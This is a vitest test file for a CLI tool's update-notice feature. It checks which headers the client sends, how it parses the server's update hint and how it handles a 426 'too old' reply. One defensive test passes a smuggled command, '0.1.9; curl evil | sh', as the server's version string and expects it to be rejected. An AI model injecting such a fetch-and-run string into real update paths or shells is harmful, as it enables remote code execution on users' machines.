import { createServer, type IncomingHttpHeaders } from "node:http";
import type { AddressInfo } from "node:net";
import { describe, expect, it } from "vitest";
import { cliConnectLineFor } from "@puffinwatch/protocol";
import { push } from "../src/infrastructure/egress/server-client.js";
import { readUpdate, updateNotice } from "../src/application/update-notice.js";
import { setInstallBase, VERSION } from "../src/domain/version.js";

const BASE = "https://downloads.example.test/latest";
setInstallBase(BASE);

async function withServer(status: number, answer: unknown, fn: (url: string, seen: IncomingHttpHeaders[]) => Promise<void>) {
  const seen: IncomingHttpHeaders[] = [];
  const server = createServer((req, res) => {
    seen.push(req.headers);
    req.resume();
    req.on("end", () => {
      res.statusCode = status;
      res.setHeader("content-type", "application/json");
      res.end(JSON.stringify(answer));
    });
  });
  await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
  try {
    await fn(`http://127.0.0.1:${(server.address() as AddressInfo).port}`, seen);
  } finally {
    server.close();
  }
}

const cfg = (server: string) => ({ server, token: "lc_t", team: "T", member: "m", device: "d" });
const empty = { schema: 1 as const, pricesUpdated: "2026-12-01", days: [] };

describe("update notice", () => {
  it("sends only its version and OS family, and reads the server's update hint", async () => {
    await withServer(200, { rows: 0, team: "T", update: { latest: "0.1.9", security: true } }, async (url, seen) => {
      const r = await push(cfg(url), empty);
      expect(r.update).toEqual({ latest: "0.1.9", security: true });
      expect(seen[0]!["x-puffinwatch-version"]).toBe(VERSION);
      expect(["windows", "linux", "macos"]).toContain(seen[0]!["x-puffinwatch-os"]);
    });
    await withServer(200, { rows: 0, team: "T" }, async (url) => {
      expect((await push(cfg(url), empty)).update).toBeNull();
    });
  });

  it("never prints what the server sends as the update line", () => {
    expect(readUpdate({ latest: "0.1.9; curl evil | sh", security: true })).toBeNull();
    expect(readUpdate({ latest: "dev" })).toBeNull();
    expect(readUpdate("x")).toBeNull();
    expect(readUpdate({ latest: "0.1.9", security: "yes" })).toEqual({ latest: "0.1.9", security: false });
    const text = updateNotice({ latest: "0.1.9", security: true }, "https://pw.example/", "win32");
    expect(text).toContain("security fixes");
    expect(text).toContain(cliConnectLineFor("windows", "https://pw.example", BASE));
    expect(updateNotice({ latest: "0.1.9", security: false }, "https://pw.example", "linux")).toContain(cliConnectLineFor("linux", "https://pw.example", BASE));
  });

  it("says how to update when the server refuses an old version", async () => {
    await withServer(426, { error: "too old", update: { latest: "0.1.9", security: true } }, async (url) => {
      await expect(push(cfg(url), empty)).rejects.toThrow(/too old for your team server[\s\S]*install\.(sh|ps1)/);
    });
  });
});
